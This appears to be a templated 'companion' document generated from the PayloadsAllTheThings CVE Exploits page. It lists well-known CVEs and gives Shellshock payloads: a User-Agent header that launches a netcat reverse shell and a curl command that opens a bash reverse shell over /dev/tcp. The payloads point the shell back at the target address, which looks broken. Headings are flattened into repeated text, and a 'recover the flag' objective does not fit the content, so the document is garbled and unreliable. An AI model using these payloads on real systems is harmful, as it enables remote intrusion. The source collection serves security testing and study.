# Common Vulnerabilities and Exposures

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EF146C3F24A8D244`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: CVE Exploits/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CVE%20Exploits/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Big CVEs in the last 15 years CVE-2017-0144 - EternalBlue CVE-2017-5638 - Apache Struts 2 CVE-2018-7600 - Drupalgeddon 2 CVE-2019-0708 - BlueKeep CVE-2019-19781 - Citrix ADC Netscaler CVE-2014-0160 - Heartbleed CVE-2014-6271 - Shellshock References

## Concept

Tools Big CVEs in the last 15 years CVE-2017-0144 - EternalBlue CVE-2017-5638 - Apache Struts 2 CVE-2018-7600 - Drupalgeddon 2 CVE-2019-0708 - BlueKeep CVE-2019-19781 - Citrix ADC Netscaler CVE-2014-0160 - Heartbleed CVE-2014-6271 - Shellshock References

## Objective

Reproduce the documented solution for Common Vulnerabilities and Exposures and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- CVE-2014-6271 - Shellshock

## Tools

curl, netcat, openssl, radare2

## Phases

### exploitation: CVE-2014-6271 - Shellshock

Shellshock, also known as Bashdoor is a family of security bug in the widely used Unix Bash shell, the first of which was disclosed on 24 September 2014. Many Internet-facing services, such as some web server deployments, use Bash to process certain requests, allowing an attacker to cause vulnerable versions of Bash to execute arbitrary commands. This can allow an attacker to gain unauthorized access to a computer system.

```bash
echo -e "HEAD /cgi-bin/status HTTP/1.1\r\nUser-Agent: () { :;}; /usr/bin/nc {target_ip} 4444 -e /bin/sh\r\n"
curl --silent -k -H "User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/{target_ip}/4444 0>&1" "https://{target_ip}/cgi-bin/admin.cgi"
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `CVE Exploits/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CVE%20Exploits/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
